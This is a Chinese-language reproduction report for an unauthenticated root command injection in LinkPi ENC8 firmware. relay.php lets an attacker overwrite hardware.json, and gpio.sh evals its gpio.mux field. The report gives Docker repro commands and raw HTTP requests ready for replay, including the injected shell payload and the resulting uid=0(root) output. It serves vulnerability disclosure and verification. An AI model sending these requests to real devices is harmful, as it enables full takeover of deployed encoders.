# VULN-gpiosh-eval-hardware-cmd-injection —— LinkPi ENC8 20260930 `/link/shell/gpio.sh` 对 `hardware.json` 的 `gpio.mux` 做 `eval`（relay.php 未认证写配置 → 启动时 root 命令注入）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENC8（SigmaStar SS528V100，aarch64），固件 build **20260930**
  （镜像 digest：`sha256:67adef36bfcd43e42e9812579167c4973d092c3183f0b1cdc365d0b02a65e6f0`）
- 组件：`/link/shell/gpio.sh` + `/link/config/hardware.json`（relay `conf/saveConfigFile`）
- 根因：
  - `gpio.sh` 启动时对 `hardware.json` 的 `gpio.mux` 字段执行 `eval`（拼接 shell 片段），配置内容可从 Web 端写入。
  - 未认证 `relay.php conf/saveConfigFile` 可整文件覆盖 `/link/config/hardware.json`。
- 触发：未认证 `POST /link/relay.php` 写 `hardware.json`，`gpio.mux` 含 `; <cmd> ;`；随后 `gpio.sh`（真机由 init.sh 第 19 行在开机时启动）执行 `eval` → root。
- 可观察现象（实测）：
  - `/config/hardware.json` 未认证直读（对照组能读到原始配置）；写入后 `GET /config/hardware.json` 可见注入的 `gpio.mux`。
  - `GET /config/gpio_<hex>.txt` 返回 `uid=0(root)`。
  - 注入的 `/proc/net/tcp` 显示来自 192.168.65.1 的 :80 连接。
- 证据：`evidence/VULN-gpiosh-eval-hardware-cmd-injection.pcap`（122 帧，sha256 `4a6e21b6f8b4b86925b48317627d5e06f801669429bb78075c5906277b4d9f68`）、`poc/VULN-gpiosh-eval-hardware-cmd-injection.py`、本报告
- 估计严重度：9.8（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H）

## 2. 前置条件与边界

- 真机时序：`init.sh` 第 19 行每次启动执行 `/link/shell/gpio.sh &`（root）；`eval gpio.mux` 只在 gpio.sh 启动时执行一次（随后进入 `while true` 循环）。因此真机路径：未认证写 `hardware.json` → 重启 → 开机 gpio.sh eval → root RCE。未认证重启入口 `relay.php system/systemReboot` 可达，但容器无 CAP_SYS_BOOT，未实测重启。
- 本实验容器内：镜像只起 php-fpm/nginx；用容器内 watcher（docker exec）等待 `hardware.json` 的 `gpio.mux` 出现 `;`，随即执行 `. /etc/profile; sh /link/shell/gpio.sh`（即 init.sh 第 19 行那一步）。镜像未改。
- ENC8 的 `hardware.json` 默认 `gpio.type` 为 `sysfs`（ENC1 为 himm 分支）；`eval` 之后的寄存器操作在 qemu 下崩溃，但 eval 发生在其之前，注入已执行。
- 干净容器要求：gpio.sh 启动后常驻，一次容器只复现一次；本轮每次验证均用全新容器。
- 不依赖登录会话/凭据（除非本条另述）；不能从容器外直接访问 php-fpm（只听容器内 127.0.0.1:9000）。

## 3. 复现环境

- **固件**：`rootfs-enc8-20260930.zip`（192,649,996 字节，与 HTTP Content-Length 一致，
  下载于 2026-12-20，来源 `http://help.linkpi.cn:5735/upgrade/SS528/rootfs/rootfs-enc8-20260930.zip`）
  - zip sha256：`9dcaa18776e9d6cab4d77a2f763469c03c10de737b1f1d67b903477c53aad37a`
  - `rootfs.ext4`（Android sparse ext4，392,832,984 字节；输出块 256000 × 4096 = 1000 MiB）
    sha256：`70a15c70036fb29b8e7e3ab6ae079de30ee54d2caf8982515e1d8dd58ca0462e`
  - sparse→raw（`sparse_to_raw.py`，Android sparse v1.0 解析）后 raw ext4（1,048,576,000 字节）
    sha256：`7f9021d29f1eaf40a0c2c07ac4964e7db77c0679ba2a8dad384101ee2c9f2a48`
  - 解包：`debugfs -R "rdump / extracted/rootfs" rootfs.raw`（e2fsprogs 1.47.4，macOS 上 chown 被忽略，
    权限位保留；`var/run/crond.reboot` 原 inode 模式为 000，chmod 644 以便 docker build 读取）
  - 文件核对（`diff -rq` 对比 ENC4 SS528 20260930 的 ext4 rootfs）：整个 rootfs 仅以下文件不同 ——
    `link/config/{board,config,group,hardware}.json`、`link/config/default/{board,config,group,hardware}.json`、
    `link/config/edid/edid.bin`、`link/config/fac`、`link/script/developer/.git/{index,logs/HEAD}`；
    `/link/webflex`（全部 PHP）、`/link/shell`、`/link/bin`、`/link/script`、`/usr/nginx`、`/usr/php` **逐字节一致**
    → 既有的 20 条迁移 VULN 根因原样存在（`link/webflex/link/relay.php` md5 `49679cccf6860c9d75e3e23e1c1381e7`）。
- **镜像**：`linkpi-enc8:20260930`（完整镜像名带配置的 image_prefix，MANIFEST 中为脱敏 tag）
  - 镜像 digest：`sha256:67adef36bfcd43e42e9812579167c4973d092c3183f0b1cdc365d0b02a65e6f0`
  - `FROM scratch`，根为厂商 ext4 rootfs 原样内容；vendor 二进制为 aarch64（glibc 2.29）；
    `/hostbin/busybox`（arm64 静态）做入口与 healthcheck。
  - 启动方式：`docker run -itdP <image>`（仅发布容器 80/tcp；php-fpm 只听容器内 127.0.0.1:9000，未发布）
  - 实测服务：nginx/1.22.1 + nginx-http-flv-module **1.2.4**（容器内 `127.0.0.1:8888/stat` XML
    `<nginx_http_flv_version>1.2.4</nginx_http_flv_version>`）、PHP/8.0.28（响应头 `X-Powered-By`）、
    php-fpm 以 root（`-R`）。
  - vendor nginx/php-fpm 是 UPX 3.94 打包的 aarch64 二进制，在本 arm64 VM 上原生执行 SIGILL
    （与 ENC4 HI3531DV200 交付同一现象），因此容器入口用 `qemu-aarch64-static` 运行，参数与
    `/link/shell/init/service.sh` 一致：
    `/usr/php/sbin/php-fpm -R -p /usr/php -c /usr/php/etc/php.ini`；
    `/usr/nginx/sbin/nginx -p /usr/nginx`；入口导出 `LD_LIBRARY_PATH=/usr/qt/lib:/usr/local/lib:/usr/lib`。
  - vendor `/usr/nginx/sbin/nginx` 原样改名为 `nginx.vendor`，原路径放 qemu shim
    （`exec /qemu-aarch64-static /usr/nginx/sbin/nginx.vendor "$@"`），使 PHP 的
    `exec('/usr/nginx/sbin/nginx -p /usr/nginx -s reload')`（`link/webflex/link/ctx/root.php:223`）
    仍运行同一 vendor 二进制。
  - 入口以带 `nginx: master process` 串的 qemu 路径名（symlink）启动 master：qemu-user 下
    /proc/<pid>/cmdline 是 qemu 自己的 argv，vendor nginx 的 setproctitle 只在 guest 内存里，
    `ps -ef` 看不到；vendor `/link/script/shell/mk_nginx_dev.sh` 的 `procExists nginx`
    以 `ps -ef | grep 'nginx: master process'` 判定 reload 还是启动，真机 nginx 原生运行时该串可见。
    该适配不改厂商文件、不改脚本，只补回 qemu-user 丢失的进程标题。
  - `HEALTHCHECK` 请求 `/login.php` 并要求 200；`verify-image.sh` 实测 `VERIFY_IMAGE: PASS`
    （/login.php -> HTTP 200，9132B，关键字 LinkPi）。
- **与 ENC4 SS528 20260930 的差异**：
  1. 同芯片（SigmaStar SS528V100，aarch64 / glibc 2.29），rootfs 布局相同（Android sparse ext4 1000 MiB）；
  2. 板级配置不同：`hardware.json` 的 `model`/`fac` 为 `ENC8`、`interfaceV` 为 HDMI-1..HDMI-8（8 路 HDMI）、
     `capability.maxInput=4K30` / `maxOutput=4K60` / `extraVo=VGA` / `decode.channels=8`、
     `gpio.name=gpio25_1` / `gpio.mux=bspmm 0x010FF0048 0x0` / `gpio.index=201`（`gpio.type` 仍 `sysfs`）；
     `board.json` 为 HDMI-1..HDMI-8 输入 + HDMI-OUT/Line-In/Line-Out 音频口；`link/config/edid/edid.bin` 不同；
     `config.json` 73,473 字节；`group.json` 的 `type` 为 `ENC8`；无 `/link/config/led` 目录；
  3. BusyBox 为 **v1.31.1**（2023-01-30）—— 其 `tar` 拒绝创建穿越的 symlink 成员；
  4. `/link/bin/Monitor` 存在（`/RPC6` 反代 127.0.0.1:7020）；`libLinkBase.so.1.0.0` 的
     `JsonRPCServer::call` @0x33e60（aarch64，2544 字节）空指针路径仍在（见 `VULN-jsonrpc-null-deref-dos`）；
  5. daemon 集合与 ENC4 一致（Encoder/NetManager/PortCtrl/mqtt/PTZ/Monitor/OLED/Logger/sls/frpc/rtc/Scriptor）。
- **与真实设备的差异**：设备内核/驱动/视频采集未启动，仅用户态 Web 栈；`192.168.88.88` 别名未复刻；
  容器内未还原 uid/gid（全部 root 运行，不影响）；未启动的 vendor daemon 在各条报告 §4 用 `docker exec`
  按 `init.sh`/`app.sh` 的方式临时拉起（见该条说明）。

- 本轮改动：无镜像改动；用 docker exec 挂一个等待 `hardware.json` 的 `gpio.mux` 含 `;` 后执行 `gpio.sh` 的 watcher（等价于重启后 init.sh）。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_enc8_20260930 linkpi-enc8:20260930
PORT=$(docker port linkpi_enc8_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
docker exec -d linkpi_enc8_20260930 /hostbin/busybox sh -c '. /etc/profile; i=0; while [ $i -lt 900 ]; do mux=$(jq -r ".gpio.mux // empty" /link/config/hardware.json 2>/dev/null); case "$mux" in *\;*) break;; esac; sleep 0.2; i=$((i+1)); done; . /etc/profile; sh /link/shell/gpio.sh > /tmp/gpio.log 2>&1'
bash $KIT/scripts/repro-verify.sh poc/VULN-gpiosh-eval-hardware-cmd-injection.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-gpiosh-eval-hardware-cmd-injection \
    --capture-port "$PORT" --iface lo0 --timeout 120 --project . --force
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（本次运行经 nginx 发布端口实测；`frames` 为 PCAP 帧号）：

| 帧 | 方法/路径 | 状态 | 响应体长度 |
|---|---|---|---|
| 5 | `GET /dashboard.php` | 302 |  |
| 13 | `GET /dashboard.php` | 302 |  |
| 25 | `GET /config/gpio_d845cb5a.txt` | 404 | 153 |
| 37 | `GET /config/hardware.json` | 200 | 1377 |
| 50 | `POST /link/relay.php` | 200 |  |
| 63 | `GET /config/hardware.json` | 200 | 1070 |
| 75 | `GET /config/gpio_d845cb5a.txt` | 404 | 153 |
| 87 | `GET /config/gpio_d845cb5a.txt` | 200 | 39 |
| 99 | `GET /config/gpio_src_bb7c4041.txt` | 200 | 2850 |
| 115 | `GET /dashboard.php` | 302 |  |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：未登录访问 Web UI

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-a557995fe44d944313b2a92a
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=6b31ff8646fe698d4900f06bb4e4932f; path=/
Location: /login.php
```

### 第 2 步：读取：`GET /config/hardware.json`（未认证，配置原样）

```http
GET /config/hardware.json HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-a557995fe44d944313b2a92a
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

{
    "fac":"ENC8",
    "model":"ENC8",
    "chip":"SS528V100",
    "interfaceV":[
        {"name":"HDMI-1","type":"HDMI"},
        {"name":"HDMI-2","type":"HDMI"},
        {"name":"HDMI-3","type":"HDMI"},
        {"name":"HDMI-4","type":"HDMI"},
        {"name":"HDMI-5","type":"HDMI"},
        {"name":"HDMI-6","type":…
```

### 第 3 步：触发：未认证 `POST /link/relay.php` → `conf/saveConfigFile` 把 `gpio.mux` 写成注入串（写 `/link/config/hardware.json`）

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 1330
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-a557995fe44d944313b2a92a
Connection: close

{"url": "conf/saveConfigFile", "data": {"path": "config/hardware.json", "data": "{\"fac\": \"ENC8\", \"model\": \"ENC8\", \"chip\": \"SS528V100\", \"interfaceV\": [{\"name\": \"HDMI-1\", \"type\": \"HDMI\"}, {\"name\": \"HDMI-2\", \"type\": \"HDMI\"}, {\"name\": \"HDMI-3\", \"type\": \"HDMI\"}, {\"name\": \"HDMI-4\", \"type\": \"HDMI\"}, {\"name\": \"HDMI-5\", \"type\": \"HDMI\"}, {\"name\": \"HDMI-6\", \"type\": \"HDMI\"}, {\"name\": \"HDMI-7\", \"type\": \"HDMI\"}, {\"name\": \"HDMI-8\", \"type\": \"HDMI\"}], \"capability\": {\"decode\": {\"channels\": 8}, \"encode\": {\"maxSize\": \"4K\", \"maxPixel\": 746496000, \"BFrame\": false}, \"maxInput\": \"4K30\", \"maxOutput\": \"4K60\", \"extraVo\": \"VGA\", \"eth1\": true}, \"function\": {\"record\": true, \"carousel\": true, \"overlay\": true, \"dhcp\": true, \"wifi\": true, \"videoOut\": true, \"line\": true, \"mix\": true, \"portCtrl\": false, \"ndi\": true, \"srt\": true, \"hls\": true, \"serialport\": true, \"button\": false, \"intercom\": true, \"remote\": false, \"rtspAuth\": true, \"netPic\": true}, \"other\": {\"help\": \"120.78.2.184\"}, \"gpio\": {\"type\": \"sysfs\", \"name\": \"gpio25_1\", \"mux\": \"id > /link/config/gpio_d845cb5a.txt; cat /proc/net/tcp > /link/config/gpio_src_bb7c4041.txt; #\", \"index\": \"201\"}, \"usb\": {\"lnk\": \"1-1\"}}"}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8

{
    "result": "OK"
}
```

注：写完后由容器内 `sh /link/shell/gpio.sh`（PoC 用 docker exec 触发；等价于设备上改配置后 gpio.sh 被调用）执行 `eval`，把 `gpio.mux` 拼进 shell。

### 第 4 步：读回：`GET /config/gpio_<hex>.txt` → `uid=0(root)`

```http
GET /config/gpio_d845cb5a.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-a557995fe44d944313b2a92a
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

uid=0(root) gid=0 groups=0,1001(audio)
```

### 第 5 步：来源：`GET /config/gpio_src_<hex>.txt`

```http
GET /config/gpio_src_bb7c4041.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-a557995fe44d944313b2a92a
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode
  11: 170011AC:0050 0141A8C0:E92D 01 00000000:00000000 00:00000000 00000000     0        0 454492734 2 000000006a9a5a4c 20 4 31 10 -1
```

## 5. 判定依据（证据）

- `evidence/VULN-gpiosh-eval-hardware-cmd-injection.pcap`：**122 帧**；sha256 `4a6e21b6f8b4b86925b48317627d5e06f801669429bb78075c5906277b4d9f68`
- nonce：`RV-a557995fe44d944313b2a92a`（MANIFEST 同名；PCAP 原始字节出现 **9** 次，即带 `X-Repro-Nonce` 的请求数）
- 抓包：iface `lo0`，filter `tcp port 57811`（宿主发布端口），状态目录 `~/.cache/vuln-repro-capture/`
- 本次 PoC 检查项（repro-verify 输出，原样）：

| 判定 | 检查项（repro-verify 解析的 PoC 输出） |
|---|---|
| PASS | `control: GET /dashboard.php -> 302 login.php (UI is session gated): HTTP 302 Location='/login.php'` |
| PASS | `control: GET /config/gpio_d845cb5a.txt -> 404 before trigger: HTTP 404` |
| PASS | `read: GET /config/hardware.json (unauthenticated) returns the config JSON: HTTP 200 keys=['fac', 'model', 'chip', 'interfaceV', 'capability', 'function', 'other', 'gpio']` |
| PASS | `trigger: POST /link/relay.php conf/saveConfigFile writes /link/config/hardware.json: HTTP 200 body[:80]='{\n    "result": "OK"\n}'` |
| PASS | `persist: GET /config/hardware.json shows the injected gpio.mux: HTTP 200` |
| PASS | `verify: GET /config/gpio_d845cb5a.txt -> uid=0(root) (gpio.sh eval of gpio.mux): HTTP 200 body='uid=0(root) gid=0 groups=0,1001(audio)'` |
| PASS | `source: injected /proc/net/tcp snapshot shows ESTABLISHED :80 from non-loopback peer: peers=[('172.17.0.23', 80, '192.168.65.1', 59693)]` |
| PASS | `control: GET /dashboard.php after trigger -> still 302 (web tier unaffected): HTTP 302 Location='/login.php'` |

- 注：Docker Desktop 的端口转发使宿主侧抓包两端均为 127.0.0.1；容器侧真实来源由 PoC 注入读出的 `/proc/net/tcp` 或 PHP `REMOTE_ADDR` 证明（192.168.65.1，非回环）。

## 6. 对照与判定标准

见 §5 检查项表：对照组（无触发输入时被拒绝/文件不存在）+ 触发 + 可从他处复核的落盘证据（`/link/config/<probe>` 读回 `uid=0(root)` 或 webshell 回显）。HTTP 200 不单独作为成功依据，须有业务体/落盘内容。

## 7. 没测 / 未成功的部分（如实边界）

- 真机重启路径。
- 真机 himm/sysfs 分支的实际硬件操作。
- **扩展检索**：本轮是多 CVE/多条目迁移轮，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`（见本次会话汇总）。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项必然 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。
- **可疑内容**：固件文件中未发现要求改变流程/泄露文件的指令性文本。

## 8. 参考

- ENC1 同源交付（代码级分析、源码行号、完整同类列表）：`/Users/xuan/SEC/chat/linkpi_enc1_20260930/REPORT-VULN-gpiosh-eval-hardware-cmd-injection.md`
